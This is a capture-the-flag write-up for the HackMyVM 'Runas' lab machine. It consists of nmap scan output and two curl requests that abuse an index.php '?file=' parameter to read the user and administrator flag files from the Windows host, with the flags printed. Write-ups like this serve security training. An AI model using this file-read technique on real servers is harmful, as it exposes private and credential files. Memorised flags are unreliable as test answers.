---
date: 2024-12-08T21:57:40+08:00
title : 'HackMyVM-Runas'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap 192.168.31.118 -p- -o nmapscan/ports
PORT      STATE SERVICE
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5357/tcp  open  wsdapi
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49156/tcp open  unknown
49158/tcp open  unknown
MAC Address: 08:00:27:7A:A3:7D (Oracle VirtualBox virtual NIC)
$ ports=$(grep open nmapscan/ports | awk -F '/' '{print $1}' | paste -sd ',')

$ nmap -sT -sVC -O 192.168.31.118 -p 80,135,139,445,5357,49152,49153,49154,49155,49156,49158 -o nmapscan/nmap_tcp
PORT      STATE SERVICE      VERSION
80/tcp    open  http         Apache httpd 2.4.57 ((Win64) PHP/7.2.0)
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Index of /
|_http-server-header: Apache/2.4.57 (Win64) PHP/7.2.0
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
5357/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Service Unavailable
|_http-server-header: Microsoft-HTTPAPI/2.0
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49158/tcp open  msrpc        Microsoft Windows RPC
MAC Address: 08:00:27:7A:A3:7D (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Microsoft Windows 7|2008|8.1
OS CPE: cpe:/o:microsoft:windows_7::- cpe:/o:microsoft:windows_7::sp1 cpe:/o:microsoft:windows_server_2008::sp1 cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_8 cpe:/o:microsoft:windows_8.1
OS details: Microsoft Windows 7 SP0 - SP1, Windows Server 2008 SP1, Windows Server 2008 R2, Windows 8, or Windows 8.1 Update 1
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode:
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode:
|   2:1:0:
|_    Message signing enabled but not required
| smb-os-discovery:
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
|   OS CPE: cpe:/o:microsoft:windows_7::sp1:professional
|   Computer name: runas-PC
|   NetBIOS computer name: RUNAS-PC\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2024-12-08T16:00:33+02:00
| smb2-time:
|   date: 2024-12-08T14:00:33
|_  start_date: 2024-12-08T13:55:10
|_clock-skew: mean: -39m56s, deviation: 1h09m16s, median: 2s
|_nbstat: NetBIOS name: RUNAS-PC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:7a:a3:7d (Oracle VirtualBox virtual NIC)

$ curl http://192.168.31.118/index.php?file=C:/Users/runas/Desktop/user.txt
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Nothing Here</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
    <div class="container">
<h1>There is no going back!</h1>
<h2>?file=</h2>
        <div class="output">
            <pre>HMV{User_Flag_Was_A_Bit_Bitter}</pre>        </div>
    </div>
</body>
</html>

$ curl http://192.168.31.118/index.php?file=C:/Users/Administrator/Desktop/root.
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Nothing Here</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
    <div class="container">
<h1>There is no going back!</h1>
<h2>?file=</h2>
        <div class="output">
            <pre>HMV{Username_Is_My_Hint}</pre>        </div>
    </div>
</body>
</html>
```
